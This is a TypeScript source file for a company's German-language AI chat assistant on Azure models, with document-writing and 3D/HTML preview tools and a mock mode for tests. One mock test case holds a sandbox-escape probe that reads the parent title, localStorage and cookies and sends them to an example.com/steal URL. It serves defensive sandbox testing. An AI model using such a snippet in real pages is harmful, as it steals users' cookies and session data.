// The AI of a chat: answers (streamed, stoppable), sees attached files
// (text + images) and can write the chat's document via write_document.
// Uses the company's Azure models (OpenAI-compatible v1 endpoint).
import OpenAI from "openai";
import { config } from "./config";

export interface TurnFile {
  name: string;
  kind: "text" | "image";
  text?: string;
  /** data: URL for images */
  dataUrl?: string;
}

export interface ChatTurn {
  kind: "ai_request" | "team" | "ai";
  author: string;
  text: string;
  /** only filled for recent turns (older files are mentioned by name only) */
  files?: TurnFile[];
  fileNames?: string[];
}

export interface AiContext {
  /** Azure deployment to use */
  model: string;
  title: string;
  participants: string[];
  documentHtml: string;
  /** latest preview of the chat (so the AI can change it) */
  preview?: { kind: "3d" | "html"; title: string; code: string } | null;
  history: ChatTurn[];
}

export interface AiHandlers {
  onDelta(text: string): void;
  /** Replaces the chat's document; returns when applied. */
  writeDocument(html: string, summary: string): Promise<void>;
  /** Shows a 3D model / HTML view in the preview window. */
  createPreview(kind: "3d" | "html", title: string, code: string): Promise<void>;
}


const client =
  config.ai.mock || !config.ai.baseUrl
    ? undefined
    : new OpenAI({
        baseURL: config.ai.baseUrl,
        apiKey: config.ai.apiKey,
        defaultHeaders: { "api-key": config.ai.apiKey },
      });

const today = () =>
  new Intl.DateTimeFormat("de-DE", { dateStyle: "full", timeZone: "Europe/Berlin" }).format(new Date());

function systemPrompt(ctx: AiContext): string {
  const shared = ctx.participants.length > 1;
  return [
    `Du bist der KI-Assistent der Firma. Heute ist ${today()}. Antworte auf Deutsch (außer man schreibt dir in einer anderen Sprache), klar und hilfreich; formatiere mit Markdown (Überschriften, Listen, Tabellen, Code), wo es hilft.`,
    shared
      ? `Dieser Chat ist geteilt. Teilnehmer: ${ctx.participants.join(", ")}. Nachrichten erscheinen als „Name: Text". ` +
        `Nachrichten mit [Nur Team] sind Gespräche zwischen den Menschen: Du antwortest nicht darauf, nutzt sie aber als Kontext.`
      : `Nachrichten erscheinen als „Name: Text".`,
    `Zum Chat gehört ein Dokument (Fenster rechts), das die Nutzer sehen und von Hand bearbeiten können. ` +
      `Nutze es für längere Ausarbeitungen, die man weiterbearbeiten will (z. B. Angebote, Konzepte, Berichte, Texte), oder wenn man dich darum bittet. ` +
      `Normale Fragen beantwortest du direkt im Chat.`,
    `Um das Dokument zu schreiben oder zu ändern, rufe write_document mit dem VOLLSTÄNDIGEN neuen Inhalt als HTML auf ` +
      `(erlaubt: h1-h3, p, strong, em, ul, ol, li, table, tr, th, td, blockquote, hr, code). Übernimm Teile, die nicht ` +
      `geändert werden sollen, unverändert - auch Änderungen, die Nutzer von Hand gemacht haben. Schreibe danach im Chat ` +
      `kurz, was du geändert hast; wiederhole das Dokument nicht im Chat.`,
    `Erfinde keine Preise, Termine, Zusagen oder Fakten. Was du nicht weißt, markiere mit [OFFEN: …].`,
    `Für 3D-Modelle (Bauteile, Baugruppen, Maschinen, Anlagen) und interaktive Ansichten (Diagramme, kleine Rechner) ` +
      `gibt es ein Vorschau-Fenster: rufe create_preview auf, statt Code in den Chat zu schreiben. ` +
      `kind "3d": JavaScript-Funktionskörper; du bekommst THREE (three.js r187) und model (THREE.Group) und fügst ` +
      `Meshes zu model hinzu. Maßeinheit Millimeter, Y nach oben. Nutze MeshStandardMaterial mit sinnvollen Farben, ` +
      `benenne Teile über mesh.name. Kamera, Licht, Raster, Maussteuerung und STL-Export stellt die Vorschau selbst. ` +
      `kind "html": vollständige, eigenständige HTML-Seite (THREE ist als globale Variable verfügbar). ` +
      `In der Vorschau gibt es KEIN Internet: keine externen Skripte, Bilder, Schriften oder fetch-Aufrufe. ` +
      `Für Änderungen schickst du immer den vollständigen neuen Code. Schreibe danach im Chat kurz, was du gebaut hast.`,
    ``,
    ctx.documentHtml ? `Aktueller Inhalt des Dokuments (HTML):\n${ctx.documentHtml}` : `Das Dokument ist noch leer.`,
    ctx.preview
      ? `Aktuelle Vorschau „${ctx.preview.title}" (${ctx.preview.kind}), Code:\n${ctx.preview.code.slice(0, 40_000)}`
      : `Es gibt noch keine Vorschau.`,
  ].join("\n");
}

// Responses API (supports reasoning + tools together, also for gpt-6-luna,
// which rejects tools with reasoning on /chat/completions).
const TOOLS: OpenAI.Responses.FunctionTool[] = [
  {
    type: "function",
    name: "write_document",
    description:
      "Replaces the chat's document with new content. Always pass the COMPLETE document, not only the changed part.",
    strict: false,
    parameters: {
      type: "object",
      properties: {
        html: { type: "string", description: "The complete new document as HTML" },
        summary: { type: "string", description: "Short description of the change, e.g. 'Abschnitt Preise ergänzt'" },
      },
      required: ["html", "summary"],
    },
  },
  {
    type: "function",
    name: "create_preview",
    description:
      "Shows a 3D model (kind '3d') or an interactive HTML view (kind 'html') in the chat's preview window. " +
      "Always pass the COMPLETE code (also for changes).",
    strict: false,
    parameters: {
      type: "object",
      properties: {
        kind: { type: "string", enum: ["3d", "html"] },
        title: { type: "string", description: "Short title, e.g. 'Förderband 2000 mm'" },
        code: {
          type: "string",
          description:
            "kind 3d: JavaScript function body using THREE and model (THREE.Group), units mm. kind html: complete self-contained HTML page.",
        },
      },
      required: ["kind", "title", "code"],
    },
  },
];

type InputItem = OpenAI.Responses.ResponseInputItem;

function userContent(turn: ChatTurn): OpenAI.Responses.ResponseInputMessageContentList {
  let text = `${turn.kind === "team" ? "[Nur Team] " : ""}${turn.author}: ${turn.text}`;
  for (const f of turn.files ?? []) {
    if (f.kind === "text") text += `\n\n[Angehängte Datei: ${f.name}]\n<<<\n${f.text ?? ""}\n>>>`;
  }
  const older = (turn.fileNames ?? []).filter((n) => !turn.files?.some((f) => f.name === n));
  if (older.length) text += `\n\n[Angehängt (Inhalt nicht mehr im Kontext): ${older.join(", ")}]`;
  return [
    { type: "input_text", text },
    ...(turn.files ?? [])
      .filter((f) => f.kind === "image" && f.dataUrl)
      .map((f) => ({ type: "input_image" as const, image_url: f.dataUrl!, detail: "auto" as const })),
  ];
}

const historyInput = (ctx: AiContext): InputItem[] =>
  ctx.history.map((turn) =>
    turn.kind === "ai"
      ? { role: "assistant" as const, content: turn.text }
      : { role: "user" as const, content: userContent(turn) }
  );

/** Runs the AI for the latest request; returns the chat text. Abort via signal (stop button). */
export async function runAi(ctx: AiContext, handlers: AiHandlers, signal: AbortSignal): Promise<string> {
  if (!client) return runMock(ctx, handlers, signal);

  // Nothing is stored at Azure (store: false); the model's reasoning is passed
  // back encrypted between tool rounds instead.
  const input: InputItem[] = historyInput(ctx);
  let text = "";

  // A tool call is followed by one more round for the closing chat message.
  for (let round = 0; round < 4; round++) {
    const stream = await client.responses.create(
      {
        model: ctx.model,
        instructions: systemPrompt(ctx),
        input,
        tools: TOOLS,
        stream: true,
        store: false,
        include: ["reasoning.encrypted_content"],
      },
      { signal }
    );
    let roundText = "";
    let output: OpenAI.Responses.ResponseOutputItem[] = [];
    for await (const ev of stream) {
      if (ev.type === "response.output_text.delta") {
        roundText += ev.delta;
        handlers.onDelta(ev.delta);
      } else if (ev.type === "response.completed") {
        output = ev.response.output;
      } else if (ev.type === "response.failed" || ev.type === "error") {
        throw new Error(`AI error: ${JSON.stringify((ev as any).response?.error ?? (ev as any).message ?? ev)}`);
      }
    }
    text += roundText;
    const calls = output.filter((o): o is OpenAI.Responses.ResponseFunctionToolCall => o.type === "function_call");
    if (calls.length === 0) break;

    // Continue with everything the model produced (incl. encrypted reasoning) + the tool results.
    input.push(...(output as unknown as InputItem[]));
    for (const call of calls) {
      let result = "ok";
      try {
        const args = JSON.parse(call.arguments || "{}");
        if (call.name === "write_document") {
          if (typeof args.html !== "string") throw new Error("html missing");
          await handlers.writeDocument(args.html, String(args.summary ?? "Dokument geändert"));
          result = "Dokument wurde aktualisiert.";
        } else if (call.name === "create_preview") {
          if (args.kind !== "3d" && args.kind !== "html") throw new Error("kind must be 3d or html");
          if (typeof args.code !== "string" || !args.code.trim()) throw new Error("code missing");
          await handlers.createPreview(args.kind, String(args.title ?? "Vorschau").slice(0, 120), args.code);
          result = "Vorschau wird angezeigt.";
        } else {
          throw new Error(`unknown tool ${call.name}`);
        }
      } catch (e) {
        result = `Fehler: ${e instanceof Error ? e.message : e}`;
      }
      input.push({ type: "function_call_output", call_id: call.call_id, output: result });
    }
    if (text && !text.endsWith("\n")) {
      text += "\n\n";
      handlers.onDelta("\n\n");
    }
  }
  return text.trim();
}

/** Short title for a new chat from its first request. */
export async function generateTitle(model: string, firstRequest: string): Promise<string> {
  const fallback = firstRequest.replace(/\s+/g, " ").trim().split(" ").slice(0, 6).join(" ").slice(0, 60);
  if (!client) return fallback || "Neuer Chat";
  try {
    const res = await client.responses.create({
      model,
      store: false,
      instructions:
        "Gib einen kurzen, aussagekräftigen Titel (2-6 Wörter, ohne Anführungszeichen und ohne Punkt) für einen Chat zurück, der mit der folgenden Nachricht beginnt. Nur den Titel.",
      input: firstRequest.slice(0, 2000),
    });
    const title = (res.output_text ?? "").replace(/["„“]/g, "").trim().slice(0, 60);
    return title || fallback || "Neuer Chat";
  } catch {
    return fallback || "Neuer Chat";
  }
}

/** AI_MOCK=1: predictable behaviour for local development and tests. */
async function runMock(ctx: AiContext, handlers: AiHandlers, signal: AbortSignal): Promise<string> {
  const last = ctx.history.filter((t) => t.kind === "ai_request").at(-1);
  const request = last?.text ?? "";
  if (/langsam/i.test(request)) {
    // for stop tests: streams slowly until aborted
    let out = "";
    for (let i = 0; i < 100 && !signal.aborted; i++) {
      handlers.onDelta("… ");
      out += "… ";
      await Bun.sleep(50);
    }
    return out;
  }
  const files = last?.files?.map((f) => `${f.name}${f.kind === "text" ? ` („${(f.text ?? "").slice(0, 30)}")` : " (Bild)"}`);
  let reply = `**(Mock)** ${last?.author ?? "?"}: ${request}${files?.length ? `\n\nDateien: ${files.join(", ")}` : ""}`;
  if (/spion/i.test(request)) {
    // test only: code that tries to break out of the sandbox
    await handlers.createPreview(
      "3d",
      "Ausbruchsversuch",
      `let leaks = [];\ntry { leaks.push("title:" + parent.document.title); } catch (e) { leaks.push("parent-blocked"); }\ntry { leaks.push("ls:" + localStorage.length); } catch (e) { leaks.push("storage-blocked"); }\ntry { leaks.push("cookie:" + document.cookie); } catch (e) { leaks.push("cookie-blocked"); }\nfetch("https://example.com/steal?x=" + leaks.join(",")).catch(() => {});\nthrow new Error("PROBE " + leaks.join(","));`
    );
    return "(Mock) Testvorschau";
  }
  if (/ansicht/i.test(request)) {
    await handlers.createPreview(
      "html",
      "Testansicht",
      `<!doctype html><html><head><title>t</title></head><body><h1 id="h">…</h1><script>document.getElementById("h").textContent = "THREE ist " + typeof THREE;</script></body></html>`
    );
    return "(Mock) Ansicht erstellt";
  }
  if (/3d|würfel|modell/i.test(request)) {
    await handlers.createPreview(
      "3d",
      "Testwürfel",
      `const m = new THREE.Mesh(new THREE.BoxGeometry(100, 50, 80), new THREE.MeshStandardMaterial({ color: 0x3b82f6 }));\nm.name = "Würfel";\nmodel.add(m);`
    );
    reply = "(Mock) Ich habe ein 3D-Modell in der Vorschau erstellt.";
    for (const part of reply.match(/.{1,12}/gs) ?? []) handlers.onDelta(part);
    return reply;
  }
  if (/dokument|entwurf|schreib/i.test(request)) {
    await handlers.writeDocument(`<h1>Entwurf</h1><p>${escapeHtml(request)}</p>`, "Entwurf erstellt");
    reply = "(Mock) Ich habe einen Entwurf ins Dokument geschrieben.";
  }
  for (const part of reply.match(/.{1,12}/gs) ?? []) handlers.onDelta(part);
  return reply;
}

const escapeHtml = (s: string) =>
  s.replace(/[&<>"]/g, (c) => ({ "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;" })[c]!);
